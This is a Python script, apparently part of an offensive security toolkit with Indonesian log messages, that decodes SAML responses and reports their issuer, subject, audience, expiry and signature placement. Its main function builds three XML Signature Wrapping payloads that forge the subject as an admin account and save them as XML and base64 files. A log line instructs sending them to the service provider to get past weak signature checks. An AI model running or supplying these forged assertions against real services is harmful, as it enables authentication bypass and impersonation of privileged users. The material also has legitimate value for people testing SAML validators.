#!/usr/bin/env python3
"""identity-federation - SAML assertion analysis and XML signature wrapping.

Decodes a SAMLResponse, reports issuer/subject/conditions/signature placement,
and generates the three XML Signature Wrapping payloads that still bypass naive
validators. Everything is produced offline for a test IdP/SP pair.
"""
import argparse
import base64
import os
import re
import sys
import zlib

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def b64d(data):
    data = data.strip().replace("\n", "")
    return base64.b64decode(data + "=" * (-len(data) % 4))


def decode_saml(value):
    text = value.strip()
    if text.startswith("<"):
        return text
    raw = b64d(value)
    if raw[:2] in (b"\x78\x9c", b"\x78\xda"):
        try:
            raw = zlib.decompress(raw, -15)
        except Exception:
            pass
    return raw.decode("utf-8", "ignore")


def analyse(xml):
    out = {
        "issuer": (re.search(r"<saml:Issuer[^>]*>(.*?)</saml:Issuer>", xml, re.S) or
                   re.search(r"<Issuer[^>]*>(.*?)</Issuer>", xml, re.S)),
        "subject": re.search(r"<NameID[^>]*>(.*?)</NameID>", xml, re.S),
        "audience": re.search(r"<Audience[^>]*>(.*?)</Audience>", xml, re.S),
        "not_on_or_after": re.search(r'NotOnOrAfter="([^"]+)"', xml),
        "signature": re.findall(r"<ds:Signature|SignatureMethod=\"([^\"]+)\"", xml),
    }
    return {k: (v.group(1) if hasattr(v, "group") else v) for k, v in out.items()}


def xsw_payloads(xml, target_cert="MIIDAjCCAqigAwIBAgIQ..."):
    """Tiga varian signature wrapping klasik."""
    m = re.search(r"(<saml:Assertion.*?</saml:Assertion>)", xml, re.S)
    if not m:
        return []
    assertion = m.group(1)
    sig = re.search(r"<ds:Signature.*?</ds:Signature>", assertion, re.S)
    sig = sig.group(0) if sig else ""
    forged = re.sub(r"<saml:NameID[^>]*>.*?</saml:NameID>",
                    "<saml:NameID>admin@target.tld</saml:NameID>", assertion, flags=re.S)
    wrapped = assertion.replace(sig, "")
    return {
        "xsw1-signature-moved": xml.replace(assertion, wrapped + sig),
        "xsw2-original-as-child": xml.replace(
            assertion, assertion.replace(sig, "") + "<evil>" + forged + "</evil>"),
        "xsw3-forged-in-object": xml.replace(
            assertion, assertion.replace(sig, "") +
            "<ds:Object>" + forged.replace("<saml:Assertion", "<saml:Assertion ") + "</ds:Object>"),
    }


def run(a):
    log.banner("identity federation")
    if a.saml:
        value = a.saml
        if value.startswith("@"):
            value = open(value[1:], encoding="utf-8", errors="ignore").read()
        elif os.path.isfile(value):
            value = open(value, encoding="utf-8", errors="ignore").read()
        try:
            xml = decode_saml(value)
        except Exception as e:
            log.err(f"decode gagal: {e}")
            return 1
        info = analyse(xml)
        for k, v in info.items():
            log.ok(f"{k:<16} {str(v)[:110]}")
        log.info(f"{len(xml)} byte XML")

        if a.xsw:
            payloads = xsw_payloads(xml)
            outdir = a.out or "xsw"
            os.makedirs(outdir, exist_ok=True)
            for name, payload in payloads.items():
                path = os.path.join(outdir, name + ".xml")
                open(path, "w").write(payload)
                b64 = base64.b64encode(payload.encode()).decode()
                open(path + ".b64", "w").write(b64)
                log.ok(f"{path} (+ .b64)")
            log.info("kirim ke SP: kalau validasi signature hanya cek 'ada signature', "
                     "salah satu varian akan diterima")
        else:
            log.info("tambahkan --xsw untuk menghasilkan payload wrapping")

        if "http://" in xml and "AuthnStatement" in xml:
            log.info("cek: HTTP-Redirect vs HTTP-POST binding, dan apakah "
                     "InResponseTo divalidasi")
        return 0

    log.info("mode lain: --saml base64 | @file")
    log.info("WS-Fed: kirim wresult; cek apakah SP memvalidasi wctx dan audience")
    return 0


def add_args(p):
    p.add_argument("--saml", default="", help="SAMLResponse base64 atau @file")
    p.add_argument("--xsw", action="store_true")
    p.add_argument("--out", default="")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="identity_federation", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
